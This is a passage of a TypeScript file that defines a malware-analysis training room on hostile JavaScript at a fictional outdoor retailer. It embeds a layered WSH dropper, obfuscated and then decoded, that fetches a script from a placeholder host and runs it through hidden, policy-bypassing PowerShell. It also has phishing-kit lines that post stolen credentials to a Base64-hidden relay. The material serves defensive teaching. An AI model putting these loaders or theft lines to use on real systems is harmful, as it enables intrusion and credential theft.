import type { RoomExperience } from "./types";
import { codebreakToMatch, interceptToSort } from "./untimed";

// "Operation Onion Skin" for the "hostile-javascript-analysis" room.
// Station task ids must match the room's task order exactly (see getRoomExperience).
//
// Tidewater Outfitters (fictional online retailer). Signature mechanic: the peel, a real
// layered sample taken apart in a simulated analysis VM (terminal), then followed into the
// logs it left (trace). Every sample is authored for the course and inert (.example hosts).
// Game mix: codebreak + intercept + spotdiff. The terminal lab is this room's one console lab:
// running a decoder in a throwaway VM with the sink swapped IS the technique being taught.
//
// Lab data differs from the graded tasks: the hotspot kit posts to docs-relay-portal.example
// (never formrelay, never the f1 location redirect); the reader works an obfuscator.io loader
// with offset 0x15e and cdn-metrics-cache.example (never f2's 0x1a0 array or static-paylane);
// the terminal and trace follow remit_advice_0912.js, files-relay.example and r.santos on
// TW-LT-3307 (never la1's Shipping_Label_44190.js, parcel-trace-cdn.example or m.haddad); the
// worksheet array uses offset 0x8c and img-cdn-pixel.example; the anatomy request is an image
// beacon, not q3's no-cors fetch; the CSP reader and the spotdiff are a different shop file
// (product.js) and domain from the web01 checkout.js case (f2, q3, qf1, wr1). No lab shows
// the ac1 inventory task or the ac2 verification-ID paste line.
//
// Separation (graded task: the lab line that teaches its idea):
//  q1: r1 intercept (.js in a ZIP runs in WSH) and the r1 hotspot primer.
//  m1, f1: r2 codebreak (escapes, fromCharCode, Base64, reversal) and the r2 reader (decoder offset).
//  o1, q2: r3 simulate (isolated, disposable, not you, sink swapped).
//  f2: r4 worksheet (rotate first, subtract the hex offset, then decode) and the terminal.
//  q3, la1: r5 anatomy (request fields) and r5 trace (script host to DNS, proxy, file, shell).
//  qf1, qf2, ac1, ac2, wr1: r6 spotdiff (what changed in a shop script), r6 CSP reader.

// ── Authored, inert lab samples (generated in the analysis VM; decode-only, never executed) ──
const WSH_LAYER1 = "var q=\";)eslaf^,0,\\\"\\\"\\\\\\\"^+p+)c3x^0(d7x0_^(])b3x0^(d7x0_[^hs;)(])^a3x0(d7^x0_[ts;^)2,p(])^93x0(d7^x0_[ts;^)83x0(d^7x0_+))^73x0(d7^x0_(])6^3x0(d7x^0_[hs=p^ rav;))^53x0(d7^x0_(tce^jbOXevi^tcA wen^=hs rav^;)])43x^0(d7x0_^[x(])33^x0(d7x0^_[ts;)(^])23x0(^d7x0_[t^s;1=])1^3x0(d7x^0_[ts;)^)03x0(d^7x0_(tc^ejbOXev^itcA we^n=ts ra^v;)(])f^2x0(d7x^0_[x;)e^slaf,)e^2x0(d7x^0_,)d2x^0(d7x0_^(])c2x0^(d7x0_[^x;))b2x^0(d7x0_^(tcejbO^XevitcA^ wen=x ^rav}]b2^x0-i[15^x0_ nru^ter{)i(^d7x0_ n^oitcnuf^;)4,15x^0_()}})^)(]\\\"tfi^hs\\\"[a(]^\\\"hsup\\\"[^a{)--n(^elihw{)^n,a(noi^tcnuf(;^]\\\"13x\\\\3^7x\\\\07x\\\\^e2x\\\\23x^\\\\37x\\\\c5^x\\\\\\\",\\\"52^x\\\\05x\\\\d^4x\\\\54x\\\\^45x\\\\52x^\\\\\\\",\\\"37x^\\\\76x\\\\e6^x\\\\96x\\\\2^7x\\\\47x\\\\^35x\\\\47x^\\\\e6x\\\\56^x\\\\d6x\\\\e^6x\\\\f6x\\\\^27x\\\\96x^\\\\67x\\\\e6^x\\\\54x\\\\4^6x\\\\e6x\\\\^16x\\\\07x^\\\\87x\\\\54^x\\\\\\\",\\\"c6^x\\\\c6x\\\\5^6x\\\\86x\\\\^35x\\\\e2x^\\\\47x\\\\07^x\\\\96x\\\\2^7x\\\\36x\\\\^35x\\\\75x^\\\\\\\",\\\"97x^\\\\46x\\\\f6^x\\\\24x\\\\5^6x\\\\37x\\\\^e6x\\\\f6x^\\\\07x\\\\37^x\\\\56x\\\\2^7x\\\\\\\",\\\"5^6x\\\\47x\\\\^96x\\\\27x^\\\\75x\\\\\\\",^\\\"e6x\\\\56^x\\\\07x\\\\f^4x\\\\\\\",\\\"5^6x\\\\07x\\\\^97x\\\\45x^\\\\\\\",\\\"d6x^\\\\16x\\\\56^x\\\\27x\\\\4^7x\\\\35x\\\\^e2x\\\\24x^\\\\44x\\\\f4^x\\\\44x\\\\1^4x\\\\\\\",\\\"4^6x\\\\e6x\\\\^56x\\\\37x^\\\\\\\",\\\"47x^\\\\87x\\\\47^x\\\\e2x\\\\2^3x\\\\37x\\\\^f2x\\\\23x^\\\\13x\\\\93^x\\\\03x\\\\f^2x\\\\27x\\\\^f2x\\\\56x^\\\\c6x\\\\07^x\\\\d6x\\\\1^6x\\\\87x\\\\^56x\\\\e2x^\\\\97x\\\\16^x\\\\c6x\\\\5^6x\\\\27x\\\\^d2x\\\\37x^\\\\56x\\\\c6^x\\\\96x\\\\6^6x\\\\f2x\\\\^f2x\\\\a3x^\\\\37x\\\\07^x\\\\47x\\\\4^7x\\\\86x\\\\^\\\",\\\"45x\\\\^54x\\\\74x^\\\\\\\",\\\"e6x^\\\\56x\\\\07^x\\\\f6x\\\\\\\"^,\\\"05x\\\\4^5x\\\\45x\\\\^84x\\\\c4x^\\\\d4x\\\\85^x\\\\e2x\\\\2^3x\\\\c4x\\\\^d4x\\\\85x^\\\\35x\\\\d4^x\\\\\\\",\\\"22^x\\\\02x\\\\5^6x\\\\c6x\\\\^96x\\\\64x^\\\\d2x\\\\02^x\\\\e6x\\\\5^6x\\\\46x\\\\^46x\\\\96x^\\\\84x\\\\02^x\\\\56x\\\\c^6x\\\\97x\\\\^47x\\\\35x^\\\\77x\\\\f6^x\\\\46x\\\\e^6x\\\\96x\\\\^75x\\\\d2x^\\\\02x\\\\37^x\\\\37x\\\\1^6x\\\\07x\\\\^97x\\\\24x^\\\\02x\\\\97^x\\\\36x\\\\9^6x\\\\c6x\\\\^f6x\\\\05x^\\\\e6x\\\\f6^x\\\\96x\\\\4^7x\\\\57x\\\\^36x\\\\56x^\\\\87x\\\\54^x\\\\d2x\\\\0^2x\\\\56x\\\\^c6x\\\\96x^\\\\66x\\\\f6^x\\\\27x\\\\0^5x\\\\f6x\\\\^e4x\\\\d2x^\\\\02x\\\\56^x\\\\87x\\\\5^6x\\\\e2x\\\\^c6x\\\\c6x^\\\\56x\\\\86^x\\\\37x\\\\2^7x\\\\56x\\\\^77x\\\\f6x^\\\\07x\\\\\\\",^\\\"e6x\\\\57^x\\\\25x\\\\\\\"^,\\\"56x\\\\3^7x\\\\f6x\\\\^c6x\\\\34x^\\\\\\\",\\\"56x^\\\\c6x\\\\96^x\\\\64x\\\\f^6x\\\\45x\\\\^56x\\\\67x^\\\\16x\\\\35^x\\\\\\\"[=15^x0_ rav^\";this[\"e\"+\"val\"](q.replace(/\\^/g,\"\").split(\"\").reverse().join(\"\"));";
const WSH_LAYER2 = "var _0x51=[\"\\x53\\x61\\x76\\x65\\x54\\x6f\\x46\\x69\\x6c\\x65\",\"\\x43\\x6c\\x6f\\x73\\x65\",\"\\x52\\x75\\x6e\",\"\\x70\\x6f\\x77\\x65\\x72\\x73\\x68\\x65\\x6c\\x6c\\x2e\\x65\\x78\\x65\\x20\\x2d\\x4e\\x6f\\x50\\x72\\x6f\\x66\\x69\\x6c\\x65\\x20\\x2d\\x45\\x78\\x65\\x63\\x75\\x74\\x69\\x6f\\x6e\\x50\\x6f\\x6c\\x69\\x63\\x79\\x20\\x42\\x79\\x70\\x61\\x73\\x73\\x20\\x2d\\x57\\x69\\x6e\\x64\\x6f\\x77\\x53\\x74\\x79\\x6c\\x65\\x20\\x48\\x69\\x64\\x64\\x65\\x6e\\x20\\x2d\\x46\\x69\\x6c\\x65\\x20\\x22\",\"\\x4d\\x53\\x58\\x4d\\x4c\\x32\\x2e\\x58\\x4d\\x4c\\x48\\x54\\x54\\x50\",\"\\x6f\\x70\\x65\\x6e\",\"\\x47\\x45\\x54\",\"\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x66\\x69\\x6c\\x65\\x73\\x2d\\x72\\x65\\x6c\\x61\\x79\\x2e\\x65\\x78\\x61\\x6d\\x70\\x6c\\x65\\x2f\\x72\\x2f\\x30\\x39\\x31\\x32\\x2f\\x73\\x32\\x2e\\x74\\x78\\x74\",\"\\x73\\x65\\x6e\\x64\",\"\\x41\\x44\\x4f\\x44\\x42\\x2e\\x53\\x74\\x72\\x65\\x61\\x6d\",\"\\x54\\x79\\x70\\x65\",\"\\x4f\\x70\\x65\\x6e\",\"\\x57\\x72\\x69\\x74\\x65\",\"\\x72\\x65\\x73\\x70\\x6f\\x6e\\x73\\x65\\x42\\x6f\\x64\\x79\",\"\\x57\\x53\\x63\\x72\\x69\\x70\\x74\\x2e\\x53\\x68\\x65\\x6c\\x6c\",\"\\x45\\x78\\x70\\x61\\x6e\\x64\\x45\\x6e\\x76\\x69\\x72\\x6f\\x6e\\x6d\\x65\\x6e\\x74\\x53\\x74\\x72\\x69\\x6e\\x67\\x73\",\"\\x25\\x54\\x45\\x4d\\x50\\x25\",\"\\x5c\\x73\\x32\\x2e\\x70\\x73\\x31\"];(function(a,n){while(n--){a[\"push\"](a[\"shift\"]())}})(_0x51,4);function _0x7d(i){return _0x51[i-0x2b]}var x=new ActiveXObject(_0x7d(0x2b));x[_0x7d(0x2c)](_0x7d(0x2d),_0x7d(0x2e),false);x[_0x7d(0x2f)]();var st=new ActiveXObject(_0x7d(0x30));st[_0x7d(0x31)]=1;st[_0x7d(0x32)]();st[_0x7d(0x33)](x[_0x7d(0x34)]);var sh=new ActiveXObject(_0x7d(0x35));var p=sh[_0x7d(0x36)](_0x7d(0x37))+_0x7d(0x38);st[_0x7d(0x39)](p,2);st[_0x7d(0x3a)]();sh[_0x7d(0x3b)](_0x7d(0x3c)+p+\"\\\"\",0,false);";
const WSH_LAYER2_PRETTY = "var _0x51 = [\n    \"\\x53\\x61\\x76\\x65\\x54\\x6f\\x46\\x69\\x6c\\x65\",\n    \"\\x43\\x6c\\x6f\\x73\\x65\",\n    \"\\x52\\x75\\x6e\",\n    \"\\x70\\x6f\\x77\\x65\\x72\\x73\\x68\\x65\\x6c\\x6c\\x2e\\x65\\x78\\x65\\x20\\x2d\\x4e\\x6f\\x50\\x72\\x6f\\x66\\x69\\x6c\\x65\\x20\\x2d\\x45\\x78\\x65\\x63\\x75\\x74\\x69\\x6f\\x6e\\x50\\x6f\\x6c\\x69\\x63\\x79\\x20\\x42\\x79\\x70\\x61\\x73\\x73\\x20\\x2d\\x57\\x69\\x6e\\x64\\x6f\\x77\\x53\\x74\\x79\\x6c\\x65\\x20\\x48\\x69\\x64\\x64\\x65\\x6e\\x20\\x2d\\x46\\x69\\x6c\\x65\\x20\\x22\",\n    \"\\x4d\\x53\\x58\\x4d\\x4c\\x32\\x2e\\x58\\x4d\\x4c\\x48\\x54\\x54\\x50\",\n    \"\\x6f\\x70\\x65\\x6e\",\n    \"\\x47\\x45\\x54\",\n    \"\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x66\\x69\\x6c\\x65\\x73\\x2d\\x72\\x65\\x6c\\x61\\x79\\x2e\\x65\\x78\\x61\\x6d\\x70\\x6c\\x65\\x2f\\x72\\x2f\\x30\\x39\\x31\\x32\\x2f\\x73\\x32\\x2e\\x74\\x78\\x74\",\n    \"\\x73\\x65\\x6e\\x64\",\n    \"\\x41\\x44\\x4f\\x44\\x42\\x2e\\x53\\x74\\x72\\x65\\x61\\x6d\",\n    \"\\x54\\x79\\x70\\x65\",\n    \"\\x4f\\x70\\x65\\x6e\",\n    \"\\x57\\x72\\x69\\x74\\x65\",\n    \"\\x72\\x65\\x73\\x70\\x6f\\x6e\\x73\\x65\\x42\\x6f\\x64\\x79\",\n    \"\\x57\\x53\\x63\\x72\\x69\\x70\\x74\\x2e\\x53\\x68\\x65\\x6c\\x6c\",\n    \"\\x45\\x78\\x70\\x61\\x6e\\x64\\x45\\x6e\\x76\\x69\\x72\\x6f\\x6e\\x6d\\x65\\x6e\\x74\\x53\\x74\\x72\\x69\\x6e\\x67\\x73\",\n    \"\\x25\\x54\\x45\\x4d\\x50\\x25\",\n    \"\\x5c\\x73\\x32\\x2e\\x70\\x73\\x31\"\n];\n(function(a, n) {\n    while (n--) {\n        a[\"push\"](a[\"shift\"]())\n    }\n})(_0x51, 4);\n\nfunction _0x7d(i) {\n    return _0x51[i - 0x2b]\n}\nvar x = new ActiveXObject(_0x7d(0x2b));\nx[_0x7d(0x2c)](_0x7d(0x2d),_0x7d(0x2e),false);\nx[_0x7d(0x2f)]();\nvar st = new ActiveXObject(_0x7d(0x30));\nst[_0x7d(0x31)] = 1;\nst[_0x7d(0x32)]();\nst[_0x7d(0x33)](x[_0x7d(0x34)]);\nvar sh = new ActiveXObject(_0x7d(0x35));\nvar p = sh[_0x7d(0x36)](_0x7d(0x37))+_0x7d(0x38);\nst[_0x7d(0x39)](p,2);\nst[_0x7d(0x3a)]();\nsh[_0x7d(0x3b)](_0x7d(0x3c)+p+\"\\\"\",0,false);";
const WSH_STRINGS_JS = "// strings.js: resolve the string array WITHOUT running the payload.\n// The array and the rotation IIFE are pasted from layer2.js; nothing else is.\nvar _0x51=[\"\\x53\\x61\\x76\\x65\\x54\\x6f\\x46\\x69\\x6c\\x65\",\"\\x43\\x6c\\x6f\\x73\\x65\",\"\\x52\\x75\\x6e\",\"\\x70\\x6f\\x77\\x65\\x72\\x73\\x68\\x65\\x6c\\x6c\\x2e\\x65\\x78\\x65\\x20\\x2d\\x4e\\x6f\\x50\\x72\\x6f\\x66\\x69\\x6c\\x65\\x20\\x2d\\x45\\x78\\x65\\x63\\x75\\x74\\x69\\x6f\\x6e\\x50\\x6f\\x6c\\x69\\x63\\x79\\x20\\x42\\x79\\x70\\x61\\x73\\x73\\x20\\x2d\\x57\\x69\\x6e\\x64\\x6f\\x77\\x53\\x74\\x79\\x6c\\x65\\x20\\x48\\x69\\x64\\x64\\x65\\x6e\\x20\\x2d\\x46\\x69\\x6c\\x65\\x20\\x22\",\"\\x4d\\x53\\x58\\x4d\\x4c\\x32\\x2e\\x58\\x4d\\x4c\\x48\\x54\\x54\\x50\",\"\\x6f\\x70\\x65\\x6e\",\"\\x47\\x45\\x54\",\"\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x66\\x69\\x6c\\x65\\x73\\x2d\\x72\\x65\\x6c\\x61\\x79\\x2e\\x65\\x78\\x61\\x6d\\x70\\x6c\\x65\\x2f\\x72\\x2f\\x30\\x39\\x31\\x32\\x2f\\x73\\x32\\x2e\\x74\\x78\\x74\",\"\\x73\\x65\\x6e\\x64\",\"\\x41\\x44\\x4f\\x44\\x42\\x2e\\x53\\x74\\x72\\x65\\x61\\x6d\",\"\\x54\\x79\\x70\\x65\",\"\\x4f\\x70\\x65\\x6e\",\"\\x57\\x72\\x69\\x74\\x65\",\"\\x72\\x65\\x73\\x70\\x6f\\x6e\\x73\\x65\\x42\\x6f\\x64\\x79\",\"\\x57\\x53\\x63\\x72\\x69\\x70\\x74\\x2e\\x53\\x68\\x65\\x6c\\x6c\",\"\\x45\\x78\\x70\\x61\\x6e\\x64\\x45\\x6e\\x76\\x69\\x72\\x6f\\x6e\\x6d\\x65\\x6e\\x74\\x53\\x74\\x72\\x69\\x6e\\x67\\x73\",\"\\x25\\x54\\x45\\x4d\\x50\\x25\",\"\\x5c\\x73\\x32\\x2e\\x70\\x73\\x31\"];\n(function(a,n){while(n--){a[\"push\"](a[\"shift\"]())}})(_0x51,4);\n_0x51.forEach(function (s, i) { console.log(\"0x\" + (i + 0x2b).toString(16), JSON.stringify(s)); });";
const WSH_STRINGS_OUT = "0x2b \"MSXML2.XMLHTTP\"\n0x2c \"open\"\n0x2d \"GET\"\n0x2e \"https://files-relay.example/r/0912/s2.txt\"\n0x2f \"send\"\n0x30 \"ADODB.Stream\"\n0x31 \"Type\"\n0x32 \"Open\"\n0x33 \"Write\"\n0x34 \"responseBody\"\n0x35 \"WScript.Shell\"\n0x36 \"ExpandEnvironmentStrings\"\n0x37 \"%TEMP%\"\n0x38 \"\\\\s2.ps1\"\n0x39 \"SaveToFile\"\n0x3a \"Close\"\n0x3b \"Run\"\n0x3c \"powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \\\"\"";
const WSH_LAYER3 = "// layer3.js: layer 2 with every _0x7d(...) call replaced by its string, then renamed.\nvar x = new ActiveXObject(\"MSXML2.XMLHTTP\");\nx.open(\"GET\", \"https://files-relay.example/r/0912/s2.txt\", false);\nx.send();\nvar st = new ActiveXObject(\"ADODB.Stream\");\nst.Type = 1;                       // adTypeBinary\nst.Open();\nst.Write(x.responseBody);\nvar sh = new ActiveXObject(\"WScript.Shell\");\nvar p = sh.ExpandEnvironmentStrings(\"%TEMP%\") + \"\\\\s2.ps1\";\nst.SaveToFile(p, 2);               // adSaveCreateOverWrite\nst.Close();\nsh.Run(\"powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File \\\"\" + p + \"\\\"\", 0, false);";

export const HOSTILE_JAVASCRIPT_ANALYSIS: RoomExperience = {
  roomId: "hostile-javascript-analysis",
  codename: "Operation Onion Skin",
  theme: "lures",
  handler: { name: "Ines Okafor", role: "Malware Analyst, Tidewater Outfitters" },
  briefing: [
    "Tidewater Outfitters. Tents, boots and kayaks, sold online to forty thousand customers a month.",
    "Every week the SOC is handed scripts it cannot read: a fax page that asks for a password, a shipping label that runs on double-click, a checkout file that changed overnight.",
    "Ines Okafor takes them apart in a throwaway lab, one layer at a time, and never in her own browser.",
    "Learn where hostile JavaScript comes from, name each disguise, peel a real sample in the VM, rebuild the request it sends, then turn it into detections that outlast the domain.",
  ],
  mission: "Read a kit's source, crack the string tricks, set up a lab that cannot bite you, peel a dropper in the VM and follow it through the logs, rebuild an exfil request, then find the injected lines and write the rules.",
  estimate: "~100 min",
  look: { primary: "#f59e0b", secondary: "#22d3ee", warn: "#f43f5e" },
  scene: "facilityhostilejavascriptanalysis",
  layout: "facility",
  stations: [
    {
      id: "habitats",
      label: "Six Habitats",
      topic: "Browser vs Windows Script Host · kits, smuggling loaders, paste lures, extensions, WSH droppers, skimmers",
      tagline: "The runtime decides the danger",
      building: "control",
      taskIds: ["hja-r1", "hja-q1"],
    },
    {
      id: "toolbox",
      label: "The Disguises",
      topic: "Escapes, fromCharCode, Base64 · string arrays and rotation · packers, JSFuck, flattening, dead code, anti-analysis",
      tagline: "Name it from its tell",
      building: "archive",
      taskIds: ["hja-r2", "hja-m1", "hja-f1"],
    },
    {
      id: "cleanroom",
      label: "The Clean Room",
      topic: "Never your browser · disposable VM, no network · node:vm is not a sandbox · swap the sink",
      tagline: "Open it where it cannot bite",
      building: "lab",
      taskIds: ["hja-r3", "hja-o1", "hja-q2"],
    },
    {
      id: "peel",
      label: "The Peel",
      topic: "Packer by sink swap · rotated string array by hand · decode, rename, describe in one sentence",
      tagline: "One layer per file",
      building: "factory",
      taskIds: ["hja-r4", "hja-f2"],
    },
    {
      id: "intent",
      label: "What It Does",
      topic: "Sources and sinks · rebuilding the request · body encodings · the next stage in proxy, DNS and Sysmon",
      tagline: "From code to the wire",
      building: "office",
      taskIds: ["hja-r5", "hja-q3", "hja-la1"],
    },
    {
      id: "detect",
      label: "Rules That Outlast It",
      topic: "Indicators, patterns, behavior · YARA with base64 and counts · Sigma with endswith and contains|all · CSP",
      tagline: "Catch the next build",
      building: "ticket",
      taskIds: ["hja-r6", "hja-qf1", "hja-qf2", "hja-cc1", "hja-ac1", "hja-ac2", "hja-wr1"],
      boss: true,
    },
  ],
  personas: {
    "hja-q1": { name: "Ines Okafor", role: "Malware Analyst", line: "Don't open it. Tell me what it can do from the file name and where it was." },
    "hja-m1": { name: "Ines Okafor", role: "Malware Analyst", line: "Six fragments, six tricks. Name each one." },
    "hja-f1": { name: "Ines Okafor", role: "Malware Analyst", line: "Eight numbers. One word." },
    "hja-o1": { name: "Ines Okafor", role: "Malware Analyst", line: "Order matters. The hash comes before anything touches the file." },
    "hja-q2": { name: "Ines Okafor", role: "Malware Analyst", line: "No eval in the file, they say. Look again." },
    "hja-f2": { name: "Ines Okafor", role: "Malware Analyst", line: "This is on our checkout. Where is it sending our customers' cards?" },
    "hja-q3": { name: "Ines Okafor", role: "Malware Analyst", line: "Before you search the proxy, say what you are searching for." },
    "hja-la1": { name: "Ines Okafor", role: "Malware Analyst", line: "One record. Read the parent before the child." },
    "hja-qf1": { name: "Ines Okafor", role: "Malware Analyst", line: "The domain will change by Friday. Write something that won't." },
    "hja-qf2": { name: "Ines Okafor", role: "Malware Analyst", line: "Catch it before it starts anything." },
    "hja-ac1": { name: "Ines Okafor", role: "Malware Analyst", line: "The broad hunt rule, its first night. Is this what it was built for?" },
    "hja-ac2": { name: "Ines Okafor", role: "Malware Analyst", line: "She says she was proving she's human." },
    "hja-wr1": { name: "Ines Okafor", role: "Malware Analyst", line: "Legal and payments will read this. Make every line count." },
  },
  briefings: {
    // ── Reading 1: habitats ──
    "hja-r1": [
      {
        kind: "hotspot",
        title: "Read the Kit's Source",
        hints: ["Look first at the parts that say where things go or who they claim to be: addresses, links, sender lines and instructions to act.", "The form's action or a fetch or XMLHttpRequest call: where typed data is sent."],
        teaches: "Reading a phishing page's source in the lab and finding the parts that collect and send credentials. It practices the reading's routes by which hostile JavaScript reaches a SOC. On the job, this is how you confirm a reported HTML attachment and get the collection endpoint to block.",
        primer: {
          title: "Where a kit gives itself away",
          points: [
            "The form's action or a fetch or XMLHttpRequest call: where typed data is sent.",
            "Hard-coded victim details (an email address pre-filled) show a targeted lure.",
            "Encoded blocks and anti-analysis checks hide the endpoint from scanners.",
          ],
          example: { label: "A different page", lines: [
            "fetch('https://cdn-assets.example/collect', {method:'POST', body: creds})",
            "The endpoint to block and search for: cdn-assets.example/collect",
          ] },
        },
        prompt: "A user forwarded secure-docs-portal.html, which shows a blurred document behind a sign-in box. You are reading its source in the lab, not running it. Click every line that is part of the theft or of hiding it; click a normal line and it tells you why it is ordinary.",
        artifact: "secure-docs-portal.html (source, opened as text in the lab VM)",
        finish: "Every hostile line found. The page fills in the victim's address for them, steals what they type, hides from right-click and from automated browsers, then sends them somewhere real so nothing seems wrong.",
        parts: [
          { id: "title", text: "<title>Secure Document Portal</title>", flag: false, note: "Any page can call itself secure. Decoration, not evidence.", style: "meta" },
          { id: "css", text: "<style>.blur { filter: blur(6px); } .box { width: 360px; margin: auto; }</style>", flag: false, note: "Styling for the blurred document and the box. Kits copy this from real pages.", style: "body" },
          { id: "hash", text: "var who = atob(location.hash.slice(1)); document.getElementById(\"em\").value = who;", flag: true, note: "The link in the email ends in #<Base64 of the victim's address>, so the page greets each victim by name and fills in the field. It also tells you which mailbox was targeted: decode the fragment.", style: "body" },
          { id: "ctx", text: "document.oncontextmenu = function () { return false; };", flag: true, note: "Right-click is disabled so a curious user cannot choose View Source. Normal sign-in pages do not do this.", style: "body" },
          { id: "bot", text: "if (navigator.webdriver) { location.replace(\"https://www.example.com/\"); }", flag: true, note: "navigator.webdriver is true in automated browsers, such as many URL scanners. The kit shows them a harmless page instead of the phish.", style: "body" },
          { id: "form", text: "<form id=\"f\"><input id=\"em\" type=\"email\"><input id=\"pw\" type=\"password\"><button>View document</button></form>", flag: false, note: "An ordinary form. On its own it sends nothing anywhere: no action, no method. What matters is the script that handles its submit.", style: "body" },
          { id: "relay", text: "var g = atob(\"aHR0cHM6Ly9kb2NzLXJlbGF5LXBvcnRhbC5leGFtcGxlL2dhdGUucGhw\");", flag: true, note: "The relay address, hidden in Base64. Decoded it is https://docs-relay-portal.example/gate.php: the kit's collection point.", style: "body" },
          { id: "post", text: "fetch(g, { method: \"POST\", body: new URLSearchParams({ u: em.value, p: pw.value, ip: \"\" }) });", flag: true, note: "The theft: a POST of the typed address and password to the relay. URLSearchParams makes the body application/x-www-form-urlencoded.", style: "body" },
          { id: "redir", text: "setTimeout(function () { location.href = \"https://portal.tidewater.example/\"; }, 900);", flag: true, note: "After the POST, the victim is sent to the company's real portal, so the experience ends somewhere familiar and few people report it.", style: "body" },
          { id: "font", text: "<link rel=\"stylesheet\" href=\"https://fonts.googleapis.com/css2?family=Inter\">", flag: false, note: "A web font from a common CDN. Kits load these to look like the real thing; it is not part of the theft.", style: "url" },
        ],
        fieldNote: "You meet this as an HTML attachment or a URL in a user report. Hunt proxy logs for POSTs to the relay host, and decode the # fragment in the mail trace's URLs to list every targeted mailbox.",
      },
      interceptToSort({
        kind: "intercept",
        title: "Hold or Release",
        hints: ["Read each card for what it actually records, then ask which bin it answers: \"Hold for analysis\", \"Release\". Judge the fact, not the wording.", "Risky routes: mail attachments (.js, .html), downloads run by wscript.exe, scripts injected into your web pages."],
        teaches: "Deciding which scripts reaching endpoints and a web shop deserve analysis, by route and behavior. It practices the reading's six routes for hostile JavaScript. On the job, this is triage before you spend lab time on a sample.",
        primer: {
          title: "Route and behavior",
          points: [
            "Risky routes: mail attachments (.js, .html), downloads run by wscript.exe, scripts injected into your web pages.",
            "Risky behavior: eval of decoded text, requests to new domains, reading form fields.",
            "Ordinary: vendor libraries from their usual source, unchanged from the last release.",
          ],
          example: { label: "Two other scripts", lines: [
            "invoice.js run by wscript.exe from Downloads: hold",
            "jquery.min.js from the site's own release, hash unchanged: release",
          ] },
        },
        prompt: "Scripts are reaching Tidewater's endpoints and shop. Hold for analysis the ones whose route or behavior makes them dangerous; release the ones that are ordinary. Decide before each lands.",
        protect: "Tidewater's endpoints",
        blockLabel: "Hold for analysis",
        passLabel: "Release",
        seconds: 12,
        items: [
          { id: "i1", text: "Invoice_88123.zip containing Invoice_88123.js", sub: "From an external sender, one 14 KB line", bad: true, why: "A .js double-clicked on Windows runs in wscript.exe with the user's rights. Nothing about an invoice needs a script." },
          { id: "i2", text: "jquery-3.7.1.min.js on the shop's own CDN path", sub: "Hash matches the published release", bad: false, why: "Minified, not obfuscated, and identical to the published library. Normal." },
          { id: "i3", text: "fax_scan.html whose body is one script with 300 KB of text", sub: "Attachment from a new sender", bad: true, why: "A page that is almost all script carrying a large blob is a loader or a kit: it builds or shows something only in the browser." },
          { id: "i4", text: "Browser extension 'PDF Tools Pro' updates", sub: "New version asks for <all_urls>, cookies and scripting", bad: true, why: "A permission jump to every site plus cookies is how a harmless extension becomes a session thief overnight." },
          { id: "i5", text: "Allowlisted password-manager extension updates", sub: "Same publisher, no new permissions", bad: false, why: "A managed extension updating without new permissions is routine." },
          { id: "i6", text: "A page writes 'powershell -w h ...' to the clipboard", sub: "Then asks the visitor to press Win+R and Ctrl+V", bad: true, why: "That is the paste lure: the script never runs the command, the user does." },
          { id: "i7", text: "The intranet sign-in page posts to the company's own identity provider", sub: "Form action on the IdP's usual host", bad: false, why: "A credential form posting to your own IdP is what sign-in is." },
          { id: "i8", text: "checkout.js changed at 03:12 with no deployment ticket", sub: "New code loads a script from a domain registered six days ago", bad: true, why: "An unplanned change to a payment page that adds an outside script is the shape of a web skimmer." },
          { id: "i9", text: "bundle.4f9c.js written by the build server", sub: "In the developers' dist folder after a pipeline run", bad: false, why: "Bundlers write minified scripts all day. Path, author and timing all fit." },
          { id: "i10", text: "analytics.js from the shop's tag manager", sub: "Same hash as last week", bad: false, why: "An unchanged, known third-party tag. Watch it, but nothing new is happening." },
        ],
        lesson: "Judge a script first by where it will run and what changed: a .js headed for WSH, a page that is all script, a permission jump, a clipboard write, an unplanned checkout change. Minified and known files are not the enemy.",
        fieldNote: "This is the mail gateway quarantine and the web file-integrity queue. Holding a sample means a copy goes to the analysis VM; releasing means you could name the reason in the ticket.",
      }, "Scripts are reaching Tidewater's endpoints and shop. Read each one's route and behavior, then sort it: hold for analysis, or release as ordinary."),
    ],

    // ── Reading 2: disguises ──
    "hja-r2": [
      codebreakToMatch({
        kind: "codebreak",
        title: "Crack the Strings",
        hints: ["Read each left-hand item and pick out its one decisive fact, then find the right-hand item that explains that fact rather than one that only shares a word.", "\\x41 and \\u0041 escapes are hex character codes."],
        teaches: "Decoding hidden strings the way samples hide them: hex and unicode escapes, character codes, base64 and reversed text. It practices the reading's obfuscation toolbox. On the job, decoded strings are usually the first indicators you extract from a sample.",
        primer: {
          title: "Common string tricks",
          points: [
            "\\x41 and \\u0041 escapes are hex character codes.",
            "String.fromCharCode(104,105) builds text from decimal codes.",
            "atob() decodes base64; split('').reverse().join('') undoes reversed text.",
          ],
          example: { label: "A different string", lines: [
            "String.fromCharCode(101,118,97,108)",
            "101 e, 118 v, 97 a, 108 l: the script calls eval",
          ] },
        },
        prompt: "Each clue is a string exactly as a sample hides it. Work out the word it produces and type it.",
        tries: 5,
        rounds: [
          { id: "c1", clue: "String.fromCharCode(101,118,97,108)", answer: "eval", why: "101 e, 118 v, 97 a, 108 l. The most hidden word in hostile JavaScript." },
          { id: "c2", clue: "\"\\x61\\x74\\x6f\\x62\"", answer: "atob", why: "Hex escapes: 0x61 a, 0x74 t, 0x6f o, 0x62 b. The browser's Base64 decoder, named so it cannot be grepped." },
          { id: "c3", clue: "atob(\"ZmV0Y2g=\")", answer: "fetch", why: "Base64 for fetch. A sink name hidden inside the decoder it will use." },
          { id: "c4", clue: "\"tpircs\".split(\"\").reverse().join(\"\")", answer: "script", why: "Reversal. Usually followed by document.createElement to load a next stage." },
          { id: "c5", clue: "\"\\u0063\\u006f\\u006f\\u006b\\u0069\\u0065\"", answer: "cookie", why: "Unicode escapes for cookie: a source worth stealing when it is not HttpOnly." },
        ],
        lesson: "Every string trick is reversible without running the code: count character codes, unescape hex and unicode, decode Base64, reverse. Do it statically, in the Decoder or CyberChef.",
      }, "Each item is a string exactly as a sample hides it. Decode it, then match it to the word it produces."),
      {
        kind: "reader",
        title: "Map the Obfuscator",
